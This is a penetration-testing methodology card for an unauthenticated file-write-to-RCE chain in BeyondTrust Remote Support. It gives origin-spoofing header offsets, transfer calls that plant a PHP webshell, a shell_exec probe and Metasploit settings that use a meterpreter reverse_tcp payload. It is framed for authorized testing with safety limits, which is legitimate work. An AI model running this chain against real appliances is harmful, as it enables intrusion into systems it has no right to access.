# BeyondTrust Remote Support MRS Origin Spoofing

`network-services-pentesting/pentesting-web/beyondtrust-remote-support-mrs-origin-spoofing.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/beyondtrust-remote-support-mrs-origin-spoofing.md)

> Unauthenticated guest sessions on BeyondTrust Remote Support let an attacker forge an MRS local source address to reach the native file-transfer provider and write a PHP webshell into the appliance webroot, yielding unauthenticated RCE (CVE-2026-102764).

## Fire when you see (fingerprints)
- BeyondTrust Remote Support appliance (tested build 24.1.2)
- Public issue menu / thin chat session-start feature exposed to unauthenticated users
- Endpoint POST /api/start_session returning guest keys (sdcust key)
- MRS protocol internals: node:router:handler addressing, 36-byte little-endian header
- /nw native-customer connection endpoint; thin-scc-wrapper / thin-scc workers
- brain and Director services (Director.GetGatewaySessionValues)
- appliance paths like BG_app_root and /app/www/public PHP document root
- .htaccess that 404s direct .php URLs but rewrites extensionless URLs to a .php file


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a BeyondTrust/Bomgar Remote Support appliance is actually in scope and live — grep `nmap-full-tcp` + CT logs for `support.`/`remote.`/`sra.`/`bomgar`-style IG hosts, hit the HTTPS issue menu, read login/footer banner for a build string (target 24.1.2) · *expect:* a reachable RS appliance with a version banner · *→* pass: P1 · fail: IG fingerprint is nginx/PHP/Cloudflare with no RS appliance → class not present here, stop.
- [P0.2] no accounts needed (chain is unauthenticated); proxy on, pick ONE disposable public issue ID, capture a clean baseline of `POST /api/start_session`; confirm operator fires every write rung by hand. Floor: this is unauth-RCE-via-arbitrary-file-write on a live appliance — treat as destructive-capable from the first byte written.

**P1 · Surface mapping**
- [P1.1] enumerate the entrypoints: HTTPS issue-menu URL, `/api/start_session`, `/nw` native-customer endpoint; confirm the public issue menu AND thin chat are both enabled (chain requires both).
- [P1.2] map the appliance internals the chain rides: `brain`, `Director` (`Director.GetGatewaySessionValues`), `thin-scc-wrapper`/`thin-scc` workers, main dispatcher handler `2048`.

**P2 · Detection probes**
- [P2.1] *trigger:* issue menu reachable · *do:* `POST /api/start_session` unauthenticated against the disposable issue ID · *expect:* TWO guest keys issued (native customer + thin `sdcust`) · *→* pass: P2.3 · fail: public issue menu or thin chat disabled → precondition missing, stop.
- [P2.2] *do:* run the msf module `check` (see Tools) · *expect:* build string in the vuln window (24.1.2) · *→* note version but do NOT treat as exploitable — `check` proves version only, not origin bypass or transfer; continue. Floor: `check` is read-only, safe.
- [P2.3] *do:* query `Director.GetGatewaySessionValues` with the thin key · *expect:* recover the thin worker's dispatcher + conference key · *→* pass: P3 · fail: worker not reachable, stop.

**P3 · Confirmation**
- [P3.1] *do:* origin-spoof deterministic test — send one MRS message with source router = the worker's ACTUAL router ID (negative control) vs one with source router = reserved `1` (header offsets in Payloads) · *expect:* actual-router-ID source rejected by the network-ingress check; source-router-`1` accepted as local by the local-address predicate · *→* pass: origin spoof real, P4. Floor: protocol probes only, nothing written yet — safe confirmation rung.

**P4 · Exploitation ladder**
- [P4.1] *do:* send `LocalFileTransfer` to the worker dispatcher with conference key + `ftsName=local`, omit `responseAddress` · *expect:* operation starts (a later mailbox error to `0:0:0` is NOT a failed transfer) · *→* pass: native provider selected, P4.2.
- [P4.2] *do:* `UploadFiles` reading `/proc/self/environ` (worker sends the file back) · *expect:* recover `BG_app_root` → `/app/www/public` PHP docroot; consume stream to EOF (procfs may advertise size 0) · *→* pass: P4.3 · fail: set msf `WritableDir` override.
- [P4.3] *do:* `DownloadAnonymousFiles` (worker receives+writes) to drop a MINIMAL benign marker `<?php echo 'IG-POC-<token>'; ?>` (NOT meterpreter) to `<BG_app_root>/app/www/public/igpoc_<token>.php` — supply absolute path + native-customer `serverAddress` + matching `downloadToken` · *expect:* bytes written (may stage `.n$t` temp then rename) · *→* pass: P4.4. Floor: ONE uniquely-named benign file; never overwrite an existing appliance file; log the path for cleanup.
- [P4.4] *do:* request `/igpoc_<token>` extensionless (`.htaccess` 404s direct `.php`, rewrites extensionless → .php) · *expect:* body echoes `IG-POC-<token>` — proves file-write + PHP parse as the site user · *→* pass: P5/P6. Floor: delete the marker immediately after capture and record removal.

**P5 · Escalation & chaining**
- [P5.1] *do:* establish the ceiling (unauth RCE) with ONE benign command marker — rewrite the file as `<?php echo shell_exec('id'); ?>`, request `/igpoc_<token>` once · *expect:* `uid=…` of the web site user (not root) · *→* ceiling = unauth RCE. Floor: scope allows only `id`/`whoami`/`hostname` markers — one command, no shell, no pivot/lateral; delete immediately.
- [P5.2] chain note: arbitrary-write-to-webroot → Related `pentesting-web/file-upload`; pivot = any other postgres/worker-writable PHP docroot widens the same primitive. Do NOT chain into lateral movement (floor).

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: baseline `start_session` (two keys); the negative-control vs source-router-`1` MRS pair (origin-spoof proof); raw req/resp of the write; the extensionless GET echoing the token and the `id` marker; the deletion confirmation. Screenshot/HAR + video PoC (program prefers video). Run the 8-gate; severity = demonstrated ceiling = unauth RCE, and ONLY if actually demonstrated on the build — msf `check` alone is not a finding. Cite CVE-2026-102764 as context, not evidence.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (e.g. "no BeyondTrust appliance in IG scope → class absent, refuted-here") + evidence ref to this card's `## Live results` and engagement memory (refutations are first-class).


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** the benign PHP marker written via the native file-transfer provider is reached as code — a GET to the extensionless `/igpoc_<token>` echoes `IG-POC-<token>` (proves arbitrary-file-write to the PHP docroot + parse as the site user), paired with the origin-spoof negative control: source-router = the worker's actual router ID is rejected, source-router = reserved `1` is accepted as local.
- **Success shapes:** `POST /api/start_session` issues two guest keys (native + thin `sdcust`); the extensionless URL echoes the unique token (write may stage a `.n$t` temp then rename); then one read-only command `<?php echo shell_exec('id'); ?>` returns Linux `uid=`/`gid=` of the site user (not root). Metasploit `check` returns version ONLY — explicitly NOT a success shape (version match = `unreached`, never a finding).
- **Benign proof (floor):** ONE uniquely-named benign marker (`igpoc_<token>.php`), never overwriting an existing appliance file; capture the token echo + one `id`; delete the marker immediately and log removal. No meterpreter/shell, no pivot/lateral.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — unauthenticated RCE as the web site user; precondition = public issue menu AND thin chat enabled on the build (recorded separately, not folded into impact).
- **Fallback:** clean deterministic oracle (token echo + `uid=`); CVE-2026-102764 and the msf `check` version are context, never evidence.

**Dedup:** per-input · key = the appliance host + the file-write→extensionless-exec sink (one chain per appliance) (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Confirm a reachable public issue ID on the HTTPS issue menu and that thin chat is enabled (both required for the chain)
- POST /api/start_session unauthenticated and observe issuance of two guest keys (native customer + thin sdcust customer)
- Metasploit module check action fingerprints the version but does NOT prove origin bypass or transfer success - must validate RCE separately
- Query Director.GetGatewaySessionValues with the thin key to recover the worker's dispatcher and conference key


## Exploitation
- Obtain two guest keys via POST /api/start_session: connect one to /nw as native customer (speaks MRS via brain), connect other as thin customer where thin-scc-wrapper accepts an unexpired sdcust key and starts thin-scc with no representative approval
- Discover thin worker's main dispatcher (handler 2048) and its conference key via Director.GetGatewaySessionValues
- Forge MRS source address: set the network message's source router field to reserved router 1 so the local-address predicate treats the customer message as local to the worker (the correct node + router 1 is accepted)
- Send LocalFileTransfer to the worker's dispatcher with conference key and ftsName=local to select native appliance files instead of the browser-delegated 'session' provider
- DownloadAnonymousFiles (worker receives bytes): supply absolute path, an MRS serverAddress controlled by the native customer, and matching downloadToken; worker fetches 'get anonymous file' over MRS and writes bytes via native provider (may write .n$t temp then rename)
- UploadFiles (worker sends a native file back): read /proc/self/environ to recover BG_app_root and avoid guessing install dir
- Write name.php into BG_app_root + /app/www/public then request /name (extensionless) to trigger PHP execution as the site user


## Escalation
- Arbitrary file write to PHP-executable webroot -> extensionless-URL request -> remote code execution as the web site user (not root)
- Write constrained only by worker filesystem permissions; no ../ traversal required since absolute path is supplied directly


## Bypasses
- Origin/source-router spoofing: router network-ingress check rejects a source router equal to its actual router ID but forwards other caller-supplied source addresses; local-address predicate separately accepts the actual router ID OR reserved router 1 -> setting source router=1 spoofs local origin
- responseAddress is only validated when nonempty; omitting it lets the operation start (later response to 0:0:0 may log a benign mailbox error - not a failed transfer)
- Webroot .htaccess 404s direct .php requests but rewrites extensionless URLs to .php - request /name instead of /name.php to execute (routing constraint, NOT an upload extension-filter bypass)
- Procfs can advertise size zero while still streaming - consume stream to EOF rather than trusting advertised length


## Payloads
```
POST /api/start_session  (unauthenticated, yields native + thin sdcust guest keys)
MRS header: source node @0x04, source router @0x08 (set to 1), dest node @0x0c, dest router @0x10, dest handler @0x14 (=2048), payload @0x24
LocalFileTransfer with ftsName=local
DownloadAnonymousFiles {path:<absolute>, serverAddress:<native-customer MRS>, downloadToken:<match>}
UploadFiles reading /proc/self/environ to leak BG_app_root
write <BG_app_root>/app/www/public/name.php then GET /name
msf: set SSL true; set ISSUE <public-issue-id>; set TARGET 0 (PHP) or TARGET 1 (Unix cmd wrapped in PHP); set PAYLOAD php/meterpreter/reverse_tcp; set WritableDir <override> if env discovery fails
```


## Tools
- Metasploit: exploit/linux/http/beyondtrust_rs_mrs_file_upload (automates both guest sessions, worker discovery, env read, native transfer, extensionless PHP request)


## Notes
- CVE-2026-102764; research validated only on Remote Support 24.1.2 - other builds/releases not confirmed
- Chain strictly requires the public issue menu AND thin chat to be enabled
- msf check detects version only; does not confirm exploitability
- WritableDir overrides the native public directory if automatic environment discovery fails
- DownloadAnonymousFiles is named from the worker's perspective (worker receives); UploadFiles sends a file back out


## Related
- pentesting-web/file-upload (arbitrary-write-to-webroot chain)
